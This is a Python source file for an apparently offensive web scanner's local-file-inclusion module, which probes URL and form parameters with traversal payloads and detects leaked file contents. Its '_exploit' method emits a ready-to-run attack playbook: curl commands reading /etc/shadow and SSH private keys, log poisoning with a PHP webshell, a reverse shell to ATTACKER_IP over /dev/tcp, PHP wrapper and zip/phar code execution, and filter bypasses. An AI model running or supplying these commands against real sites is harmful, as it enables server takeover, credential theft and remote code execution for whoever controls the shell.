import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import LFI_PAYLOADS, FILE_SIGNATURES

class LFIScanner(BaseScanner):
    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        if not self.config.lfi:
            return []
        vulns = []
        for url in urls:
            vulns.extend(self._url(url))
        for form in forms:
            vulns.extend(self._form(form))
        return vulns

    def _url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        if not params:
            return vulns

        lfi_params = ['file', 'page', 'path', 'include', 'doc', 'folder', 'root', 
                     'pg', 'style', 'pdf', 'template', 'php_path', 'document']
        
        candidates = [p for p in params if any(l in p.lower() for l in lfi_params)]
        if not candidates:
            candidates = list(params.keys())[:3]

        self.log(f"LFI → {url[:60]}...")

        for param in candidates:
            for payload in LFI_PAYLOADS:
                r = self.get(self._inject(url, param, payload))
                if r:
                    v = self._check(r.text, url, param, payload)
                    if v:
                        vulns.append(v)
                        self.log(f"LFI: {param}", "vuln")
                        return vulns

        return vulns

    def _form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        if not form.fields:
            return vulns

        for field in form.fields:
            if field.field_type not in ('text', 'hidden'):
                continue
            
            lfi_names = ['file', 'page', 'path', 'include', 'doc', 'template']
            if not any(l in field.name.lower() for l in lfi_names):
                continue

            base = {f.name: f.value or 'test' for f in form.fields if f.name}

            for payload in LFI_PAYLOADS[:15]:
                data = base.copy()
                data[field.name] = payload
                
                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
                if r:
                    v = self._check(r.text, form.action, field.name, payload)
                    if v:
                        vulns.append(v)
                        self.log(f"LFI Form: {field.name}", "vuln")
                        return vulns

        return vulns

    def _check(self, text: str, url: str, param: str, payload: str) -> Vulnerability | None:
        for file, patterns in FILE_SIGNATURES.items():
            for p in patterns:
                if re.search(p, text, re.MULTILINE):
                    return Vulnerability(
                        vuln_type=VulnType.LFI,
                        severity=Severity.HIGH,
                        url=url,
                        param=param,
                        payload=payload,
                        evidence=text[:500],
                        description=f"Local File Inclusion in '{param}'",
                        impact="Read arbitrary files. Source code disclosure. Potential RCE via log poisoning.",
                        remediation="Whitelist allowed files. Never use user input in file paths.",
                        exploit=self._exploit(url, param),
                        cvss=7.5,
                        confidence=0.9,
                    )

        if 'php://filter' in payload and re.search(r'[A-Za-z0-9+/]{50,}', text):
            return Vulnerability(
                vuln_type=VulnType.LFI,
                severity=Severity.HIGH,
                url=url,
                param=param,
                payload=payload,
                evidence="Base64 encoded file content",
                description=f"LFI via PHP filter in '{param}'",
                impact="Source code disclosure.",
                remediation="Disable allow_url_include. Whitelist files.",
                exploit=self._exploit(url, param),
                cvss=7.5,
                confidence=0.85,
            )

        return None

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _exploit(self, url: str, param: str) -> str:
        return f"""# LFI Exploitation - Parameter: {param}
# Vulnerable URL: {url}

# ===== 1. READ SENSITIVE FILES =====
# Linux:
curl.exe "{self._inject(url, param, '../../../../etc/passwd')}"
curl.exe "{self._inject(url, param, '../../../../etc/shadow')}"
curl.exe "{self._inject(url, param, '../../../../etc/hosts')}"
curl.exe "{self._inject(url, param, '../../../../proc/self/environ')}"
curl.exe "{self._inject(url, param, '../../../../root/.bash_history')}"
curl.exe "{self._inject(url, param, '../../../../home/*/.ssh/id_rsa')}"

# Windows:
curl.exe "{self._inject(url, param, '..\\..\\..\\..\\windows\\win.ini')}"
curl.exe "{self._inject(url, param, '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts')}"

# ===== 2. PHP SOURCE CODE DISCLOSURE =====
curl.exe "{self._inject(url, param, 'php://filter/convert.base64-encode/resource=index.php')}"
curl.exe "{self._inject(url, param, 'php://filter/convert.base64-encode/resource=config.php')}"
curl.exe "{self._inject(url, param, 'php://filter/convert.base64-encode/resource=../config.php')}"

# Decode the base64:
curl.exe -s "{self._inject(url, param, 'php://filter/convert.base64-encode/resource=index.php')}" | base64 -d

# ===== 3. LOG POISONING TO RCE =====
# Step 1: Inject PHP code into access log via User-Agent
curl.exe -H "User-Agent: <?php system($_GET['c']); ?>" "{url}"

# Step 2: Include the log file with command
curl.exe "{self._inject(url, param, '/var/log/apache2/access.log')}&c=id"
curl.exe "{self._inject(url, param, '/var/log/nginx/access.log')}&c=id"
curl.exe "{self._inject(url, param, '/var/log/httpd/access_log')}&c=id"

# Reverse shell via log poisoning:
curl.exe "{self._inject(url, param, '/var/log/apache2/access.log')}&c=bash%20-i%20%3E%26%20/dev/tcp/ATTACKER_IP/4444%200%3E%261"

# ===== 4. PROC ENVIRON RCE =====
# Step 1: Inject PHP in User-Agent
curl.exe -H "User-Agent: <?php system($_GET['c']); ?>" "{url}"

# Step 2: Include /proc/self/environ
curl.exe "{self._inject(url, param, '/proc/self/environ')}&c=id"

# ===== 5. PHP WRAPPERS FOR RCE =====
# data:// wrapper (if allow_url_include=On)
curl.exe "{self._inject(url, param, 'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8%2B')}&c=id"

# php://input (POST body becomes PHP code)
curl.exe -X POST "{self._inject(url, param, 'php://input')}" -d "<?php system('id'); ?>"

# expect:// wrapper (if enabled)
curl.exe "{self._inject(url, param, 'expect://id')}"

# ===== 6. ZIP/PHAR WRAPPER =====
# Create malicious zip:
echo '<?php system($_GET["c"]); ?>' > shell.php
zip shell.zip shell.php
# Upload shell.zip then:
curl.exe "{self._inject(url, param, 'zip://uploads/shell.zip%23shell.php')}&c=id"
curl.exe "{self._inject(url, param, 'phar://uploads/shell.phar/shell.php')}&c=id"

# ===== 7. NULL BYTE (PHP < 5.3.4) =====
curl.exe "{self._inject(url, param, '../../../../etc/passwd%00')}"
curl.exe "{self._inject(url, param, '../../../../etc/passwd%00.php')}"

# ===== 8. BYPASS TECHNIQUES =====
# Double encoding:
curl.exe "{self._inject(url, param, '..%252f..%252f..%252fetc/passwd')}"
# UTF-8 encoding:
curl.exe "{self._inject(url, param, '..%c0%af..%c0%af..%c0%afetc/passwd')}"
# Path truncation:
curl.exe "{self._inject(url, param, '....//....//....//etc/passwd')}"
"""
